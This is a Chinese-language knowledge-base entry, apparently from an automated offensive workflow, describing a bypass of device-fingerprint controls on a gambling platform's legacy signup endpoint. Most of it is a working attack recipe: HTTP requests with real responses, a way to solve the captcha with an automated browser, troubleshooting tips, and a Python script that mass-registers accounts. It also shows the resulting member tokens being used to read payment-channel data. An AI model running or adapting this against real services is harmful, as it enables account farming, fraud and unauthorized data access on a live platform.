# gameplat / 122体育 kc186（license=186）：遗留 `/api/auth/signup` 未挂 GeeGuard(20006) 设备指纹门禁

## 一句话

同一租户下，前端使用的 `POST /api/auth/v2/signup` 会返回 `code=20006` 强制 GeeGuard 设备指纹，
而**遗留别名 `POST /api/auth/signup` 完全没有这道门**。真解极验4（20003 那道门仍然真实校验）后，
`geeToken` 省略 / 空串 / 任意非空串都能注册成功并拿到**真实会员令牌**。

> 与 kb id=615（GeeGuard 只校验 geeToken 非空，任意串绕过）的区别：
> 615 是「20006 这道门形同虚设，给个非空串就过」；
> 本条是「某个端点根本没挂这道门，geeToken 连字段都不用给」。
> 两者都要求先真解极验4。实际打法上本条更省事：直接打 `/api/auth/signup`，不必再碰 geeToken。

## 适用面

- gameplat / 122体育 / CN7 系多租户博彩 SaaS，`kc<license>` 世代（本例 `version=kc186-RELEASE`、`license=186`）。
- 前端 bundle 里能 grep 到 `AuthService`、`/api/auth/v2/signup`、`initGeetest4`、`initGeeGuard`。
- 后端 Spring Boot，Cloudflare 前置（`/api/version` 可直接读版本与 license）。

## 门禁模型

| 顺序 | 门禁 | 失败回显 | 真相 |
|---|---|---|---|
| 1 | 极验4 | `code=20003` | 真实校验，必须解通 |
| 2 | GeeGuard 设备指纹 | `code=20006` | **仅 v2 端点挂载；遗留 `/api/auth/signup` 不挂** |

## 前置条件

1. 能访问目标（本例 Cloudflare 后）。本机有系统代理时：
   `curl --noproxy '*'`，Python 用 `requests.Session().trust_env=False`。
   否则代理页/CF 挑战页会造出假 200。
2. 从该实例前端 bundle 取两样东西（不要跨实例硬编码）：
   - RSA-1024 公钥：`MIGfMA0GCS...`（用于 `password`）
   - 极验4 `captcha_id`：本例 `3eb3e8b44eb91c0cac53dc2ba89f6bce`
3. 一个能真实解极验4 的环境：Playwright Chromium 加载官方 `initGeetest4.js` + `captcha_id`，
   走完 `/verify` 拿四字段 `lot_number / captcha_output / pass_token / gen_time`。
   - `gen_time` 约 2 分钟有效；
   - **同一个 seccode 只能成功提交一次**，要多次注册就每次各解一次。
4. 每请求间隔 ≥3s。

## 复现步骤

### 0) 指纹定界

```http
GET https://<api-host>/api/version
```

```json
{"version":"kc186-RELEASE","license":186,...}
```

（不同实例 `version` 会变，`license` 即租户号。）

### 1) 无票据基线（确认极验4 仍在）

```http
POST https://<api-host>/api/auth/signup
Content-Type: application/x-www-form-urlencoded

username=u_base0&password=abc&dialCode=86
```

```json
{"code":20003,"succeed":false,"message":""}
```

`20003` = 极验4 这道门是真的，先解决它。

### 2) 真解极验4 后打遗留端点（核心）

```http
POST https://<api-host>/api/auth/signup HTTP/1.1
Host: <api-host>
Content-Type: application/x-www-form-urlencoded
Origin: https://<api-host>
User-Agent: <Chrome UA>

username=u_test_b1
&password=<base64(RSA1024-PKCS1v15('Aa123456'))>
&dialCode=86
&lot_number=<真解>
&captcha_output=<真解>
&pass_token=<真解>
&gen_time=<真解>
```

**不传 `geeToken`。**

```json
HTTP 200, SIZE 1719
{"code":0,"message":"操作成功","data":{
  "accessToken":"eyJhbGciOiJIUzUxMiJ9...<REDACTED>",
  "refreshToken":"eyJhbGciOiJIUzUxMiJ9...<REDACTED>",
  "tokenExpireIn":1794453906000,
  "fingerId":null,
  "useInfo":{"nickname":"<随机>","dialCode":"86","phone":null,...}}}
```

`geeToken` 三种写法实测均成功（各建出不同账号）：

```text
不传                 -> code=0
geeToken=            -> code=0
geeToken=FAKE_xxx    -> code=0
```

### 3) 令牌有效性回证

```http
GET https://<api-host>/api/user/info HTTP/1.1
Authorization: Bearer <accessToken>
timestamp: <ms>
sign: <16hex>
version: <前端版本>
client-type: web
device-id: <32hex>
lang: zh-CN
```

```json
HTTP 200, SIZE 1114
{"code":0,"data":{
  "account":"u_test_b1",
  "userType":"M",
  "agentLevel":null,
  "balance":0.0000,
  "registerIp":"<出口IP>",
  "status":1,
  "registerTime":1794194533000, ...}}
```

`userType=M` + account 与自建号一致 → 是真实会员会话，不是伪 token。

### 4) 端点差异对照（必做）

同一份 body、同样不带 `geeToken`，打前端真实端点：

```http
POST https://<api-host>/api/auth/v2/signup
```

```json
HTTP 200, SIZE 397
{"code":20006,"data":"PYK/4bSJiT+xxt5Im4QVz4SCclMFDgo/...","succeed":false,"message":""}
```

→ 证明是**端点级门禁不一致**，不是租户级/全局关闭。

### 5) 会员侧读面（可选）

```http
GET /api/recharge/get_pay_types/v2
GET /api/recharge/get_accounts_channels?payType=USDT
Authorization: Bearer <accessToken>
```

```json
{"code":0,"data":[
  {"id":72,"payType":"USDT","account":"888888888888","name":"<REDACTED>","bankAddress":"BEP20"},
  {"id":4,"account":"DFGHDG","name":"<REDACTED>","bankAddress":"TRC20","minAmountPerOrder":100,"maxAmountPerOrder":2000},
  {"id":61,"account":"虚拟币收款地址","bankAddress":"ERC20"}, ... 共 7 条]}
```

说明会员令牌可直接读平台出/入金通道配置。注意：不同租户的数据真实度不同，
本租户 TRC20 账户明显是占位数据，**不能**直接当真实收款地址用于资金链判断。

## 判据表

| 现象 | 含义 |
|---|---|
| 遗留端点 `code=0` + `data.accessToken` 非空 | **成立**，账号真实创建 |
| `code=20006` | 你打的是 v2；改打 `/api/auth/signup`（或退化用 kb 615 的 geeToken 非空绕过） |
| `code=20003`（带/不带票据） | 极验4 未通过 / gen_time 过期 / seccode 复用；先解决极验 |
| 账号已存在 | 换 username |
| HTTP 200 但 body 是 HTML/SPA | 命中代理页或 nginx 兜底，不是真接口 |

## 失败常见原因

1. `password` 少做 base64 外层：前端格式是 `base64(RSA(PKCS1v15(plain)))`。
2. 用了别的实例/世代的 RSA 公钥（各实例可能不同，必须从目标 bundle 取）。
3. 极验 `gen_time` 过期，或复用同一 seccode（→ 20003）。
4. 走了系统代理，拿到代理页假 200（务必 `--noproxy '*'` / `trust_env=False`）。
5. 只测了 v2 端点看到 20006 就判定失败，漏掉遗留别名。

## 最小 Python 骨架

```python
import base64, time, uuid, requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

HOST = "https://<api-host>"
pub  = serialization.load_pem_public_key(open("rsa_pub.pem", "rb").read())

def rsa_b64(msg: bytes) -> str:
    return base64.b64encode(pub.encrypt(msg, padding.PKCS1v15())).decode()

s = requests.Session()
s.trust_env = False          # 关键：别走系统代理

H = {
    "timestamp":   str(int(time.time() * 1000)),
    "sign":        uuid.uuid4().hex[:16],
    "version":     "<前端版本>",
    "client-type": "web",
    "device-id":   uuid.uuid4().hex,
    "lang":        "zh-CN",
    "Origin":      HOST,
}

body = {
    "username": f"u_{uuid.uuid4().hex[:8]}",
    "password": rsa_b64(b"Aa123456"),
    "dialCode": "86",
    "lot_number":     LOT,      # Playwright 真解极验4
    "captcha_output": CAPTCHA,
    "pass_token":     PASS_TOKEN,
    "gen_time":       GEN_TIME,
    # "geeToken": "FAKE",       # 遗留端点不需要；v2 端点才需要
}

r = s.post(f"{HOST}/api/auth/signup", headers=H, data=body, verify=False, timeout=20)
print(r.status_code, r.text[:400])
```

## 影响

- 匿名可无限自建会员账号，平台「防多账号 / 反设备农场」风控在**注册面完全失效**。
- 注册即下发真实会员令牌，直接打开会员侧支付通道、个人资料、充值账户清单等读面 ——
  后续任何会员级利用的资金链前置条件。
- 遗留别名类端点普遍缺少新版风控挂载；对 kc<license> 世代做指纹时，应优先把
  `/api/auth/signup` 这类无 `v2` 的老路径全部列一遍再判型。

## 产物

`/opt/artex/data/tasks/4/i16640/{out_signup_fake.json,pair_step1_nogee.json,emptygee.json,v2_nogee.json,authread1.json,chan_usdt_full.json,gee_result*.json}`